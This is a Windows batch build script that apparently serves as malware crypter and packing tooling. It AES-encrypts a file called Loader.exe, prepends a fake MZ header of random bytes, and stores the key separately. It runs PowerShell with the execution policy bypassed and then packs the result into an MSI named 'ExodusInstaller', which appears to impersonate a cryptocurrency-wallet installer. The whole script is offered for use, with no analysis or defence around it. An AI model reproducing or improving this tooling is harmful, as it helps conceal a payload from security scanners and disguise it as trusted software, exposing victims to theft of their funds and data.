@echo off
set "EXTRA_DIR=%~dp0"
set "INPUT_EXE=C:\123\RMM_Snagruzkoi\install\Loader.exe"
set "SRC_EXE=%EXTRA_DIR%123_src.exe"
set "ENC_EXE=%EXTRA_DIR%123.exe"

if not exist "%INPUT_EXE%" ( echo ERROR: Loader.exe not found & exit /b 1 )
copy /Y "%INPUT_EXE%" "%SRC_EXE%" >nul
echo Copied to 123_src.exe

echo === Step 0: Encrypt 123_src.exe -> 123.exe ===
set "PS1=%TEMP%\enc_payload.ps1"
echo $src = '%SRC_EXE%'                                                                > "%PS1%"
echo $dst = '%ENC_EXE%'                                                                >> "%PS1%"
echo $keyFile = '%EXTRA_DIR%payload_key.json'                                          >> "%PS1%"
echo $rng = [Security.Cryptography.RandomNumberGenerator]::Create()                   >> "%PS1%"
echo $key = New-Object byte[] 32                                                       >> "%PS1%"
echo $iv  = New-Object byte[] 16                                                       >> "%PS1%"
echo $rng.GetBytes($key)                                                               >> "%PS1%"
echo $rng.GetBytes($iv)                                                                >> "%PS1%"
echo $aes = [Security.Cryptography.Aes]::Create()                                     >> "%PS1%"
echo $aes.Key = $key                                                                   >> "%PS1%"
echo $aes.IV  = $iv                                                                    >> "%PS1%"
echo $aes.Mode = [Security.Cryptography.CipherMode]::CBC                              >> "%PS1%"
echo $aes.Padding = [Security.Cryptography.PaddingMode]::PKCS7                        >> "%PS1%"
echo $plain = [IO.File]::ReadAllBytes($src)                                            >> "%PS1%"
echo $enc = $aes.CreateEncryptor().TransformFinalBlock($plain, 0, $plain.Length)      >> "%PS1%"
echo $header = New-Object byte[] 64                                                    >> "%PS1%"
echo $rng.GetBytes($header)                                                            >> "%PS1%"
echo $header[0] = 0x4D                                                                 >> "%PS1%"
echo $header[1] = 0x5A                                                                 >> "%PS1%"
echo $out = $header + $enc                                                             >> "%PS1%"
echo [IO.File]::WriteAllBytes($dst, $out)                                              >> "%PS1%"
echo $k = [Convert]::ToBase64String($key)                                              >> "%PS1%"
echo $i = [Convert]::ToBase64String($iv)                                               >> "%PS1%"
echo $cfg = [pscustomobject]@{key=$k; iv=$i} ^| ConvertTo-Json -Compress              >> "%PS1%"
echo [IO.File]::WriteAllText($keyFile, $cfg)                                           >> "%PS1%"
echo Write-Host ('  plain: ' + $plain.Length + ' bytes, encrypted: ' + $out.Length + ' bytes') >> "%PS1%"

powershell -NoProfile -ExecutionPolicy Bypass -File "%PS1%"
if errorlevel 1 ( echo ERROR: encryption failed & exit /b 1 )
echo Step 0 done.

set "EXE_PATH=%ENC_EXE%"

powershell -NoProfile -Command "[IO.File]::WriteAllText('%TEMP%\msi_name.txt', 'ExodusInstaller')"
call "%EXTRA_DIR%build_and_pack.bat" < "%TEMP%\msi_name.txt"
